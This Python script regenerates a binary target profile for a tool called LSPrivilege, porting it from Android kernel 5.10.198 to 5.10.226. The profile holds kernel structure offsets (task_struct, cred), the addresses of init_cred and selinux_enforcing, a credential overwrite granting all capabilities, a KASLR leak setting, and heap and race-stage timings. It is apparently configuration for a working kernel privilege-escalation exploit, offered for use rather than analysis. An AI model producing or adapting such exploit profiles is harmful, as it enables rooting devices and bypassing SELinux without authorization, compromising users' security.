# -*- coding: utf-8 -*-
"""Regenerate the LSPrivilege PRIV1 profile with byte-exact layout.
Step 1: reproduce the proven profile.bin from its own values (round-trip check).
Step 2: emit the 5.10.226 profile with only kernel-dependent values changed."""
import struct, sys

MAGIC, VER = 0x0D000721, 2
FE, BE, WIRE_SELECT = 1, 1, 2
U64 = 0xFFFFFFFFFFFFFFFF

# --- values copied verbatim from the proven profile.bin (2026-12-15 01:10) ---
BASE = dict(
    release="5.10.198-android12-9-00016-g26d1d5093064-ab11282459",
    meta=[("kernel_major", 5), ("recommend_shizuku", 1), ("fallback_route", 0), ("safe_mode", 0)],
    task_struct=[("prio", 0x84), ("normal_prio", 0x8c), ("sched_task_group", 0x310),
                 ("pi_lock", 0x86c), ("pi_waiters", 0x880), ("pi_top_task", 0x890),
                 ("pi_blocked_on", 0x898), ("pid", 0x5c8), ("tgid", 0x5cc),
                 ("atomic_flags", 0x590), ("real_cred", 0x778), ("cred", 0x780),
                 ("comm", 0x790), ("tasks", 0x4c8), ("seccomp", 0x790)],
    cred=[("copy_size", 192), ("usage_offset", 0), ("usage_value", 0x40000000),
          ("caps_offset", 40), ("caps_count", 5), ("caps_value", U64),
          ("ref_count", 3), ("ref0_offset", 88), ("ref1_offset", 96), ("ref2_offset", 112),
          ("ref0_image", 0xffffffc00a79f660), ("ref1_image", 0xffffffc00a79f6f8),
          ("ref2_image", 0xffffffc00a7a0b88)],
    offset=[("init_task", 41467584), ("init_cred", 41552608), ("empty_zero_page", 43499520),
            ("root_task_group", 43520064), ("selinux_enforcing", 44239768),
            ("selinux_blob_sizes", 36602488), ("security_hook_heads", 36600808),
            ("slide_nfulnl_logger", 41423776), ("slide_loggers_0_1", 41423576),
            ("slide_boot_id", 44366773)],
    kernel=[("kernel_phys_load", 0xA8000000), ("kernel_phys_offset", 0x80000000),
            ("kernelsnitch_collisions", 4), ("mm_struct_sz", 960)],
    cpus=[("main", 0), ("consumer", 1)],
    heap=[("prepare_max_attempts", 24), ("prepare_timeout_ms", 240000),
          ("kernelsnitch_timeout_ms", 60000)],
    race=[("route_wait_ms", 1000), ("route_done_timeout_ms", 300000),
          ("setup_settle_us", 50000), ("state_poll_interval_us", 1000)],
    stages=[("w1_attempts", 15), ("w1_settle_us", 100000), ("w1_scratch_repair_attempts", 3),
            ("w2_attempts", 15), ("w2_settle_us", 100000), ("w3_chain_rounds", 3),
            ("w3_attempts", 6), ("w3_settle_us", 50000)],
    handoff=[("pre_dispatch_settle_ms", 2000), ("module_poll_attempts", 30),
             ("module_poll_interval_ms", 100), ("enforce_poll_attempts", 200),
             ("enforce_poll_interval_ms", 100)],
    consumer=[("max_calls", 1), ("burst_calls", 1)],
    select_stack=[("waiter_shift", -2), ("enter_delay_us", 50000),
                  ("timeout_us", 200000), ("compact_waiter", 1)],
)
ORDER = ["meta", "task_struct", "cred", "offset", "kernel", "cpus", "heap",
         "race", "stages", "handoff", "consumer", "select_stack"]
NAME = {"meta": "meta", "task_struct": "task_struct", "cred": "cred", "offset": "offset",
        "kernel": "kernel", "cpus": "execution.recommended_cpus", "heap": "execution.heap",
        "race": "execution.race", "stages": "execution.stages",
        "handoff": "execution.handoff", "consumer": "execution.consumer",
        "select_stack": "route.select_stack"}


def build(cfg, path):
    out = bytearray()
    rel = cfg["release"].encode()
    out += struct.pack("<IHHHHHH", MAGIC, VER, FE, BE, WIRE_SELECT, len(rel), 0)  # 16B, 2B pad
    out += rel
    secs = [(NAME[k], cfg[k]) for k in ORDER if cfg.get(k)]
    out += struct.pack("<H", len(secs))
    for nm, ents in secs:
        nb = nm.encode()
        out += bytes([len(nb)]) + nb + struct.pack("<I", len(ents))
        for k, v in ents:
            kb = k.encode()
            out += bytes([len(kb)]) + kb + struct.pack("<Q", v & U64)
    open(path, "wb").write(out)
    return bytes(out)


if __name__ == "__main__":
    orig = open(r"../../profiles/5.10.198/profile.bin", "rb").read()
    rt = build(BASE, r"profile_roundtrip.bin")
    print("round-trip: len %d vs %d  %s" % (len(rt), len(orig), "IDENTICAL" if rt == orig else "DIFFER"))
    if rt != orig:
        for i, (a, b) in enumerate(zip(rt, orig)):
            if a != b:
                print("  first diff at 0x%x: new=%02x orig=%02x" % (i, a, b)); break
        sys.exit(1)

    NEW = {k: (list(v) if isinstance(v, list) else v) for k, v in BASE.items()}
    NEW["release"] = "5.10.226-android12-9-00047-g4968e29b7f92-ab12786767"
    new_offset = {
        "init_task": 0x279be80, "init_cred": 0x27b0a60, "empty_zero_page": 0x298d000,
        "root_task_group": 0x2992040, "selinux_enforcing": 0x2a41b90,
        "selinux_blob_sizes": 0x22f3620, "security_hook_heads": 0x22f2f88,
        "slide_nfulnl_logger": 0x2791338, "slide_loggers_0_1": 0x2791270,
        "slide_boot_id": 0x2a60bbd,
    }
    NEW["offset"] = [(k, new_offset[k]) for k, _ in BASE["offset"]]
    new_ref = {"ref0_image": 0xffffffc00a7af5e0, "ref1_image": 0xffffffc00a7af678,
               "ref2_image": 0xffffffc00a7b0b08}
    NEW["cred"] = [(k, new_ref.get(k, v)) for k, v in BASE["cred"]]
    # 5.10.226 上 seccomp 字段偏移与碰撞次数也有变化（5.10.198: seccomp=0x790, collisions=4）
    NEW["task_struct"] = [(k, 0x848 if k == "seccomp" else v) for k, v in NEW["task_struct"]]
    NEW["kernel"] = [(k, 8 if k == "kernelsnitch_collisions" else v) for k, v in NEW["kernel"]]
    out = build(NEW, r"profile_226.bin")
    print("wrote profile_226.bin  %d bytes" % len(out))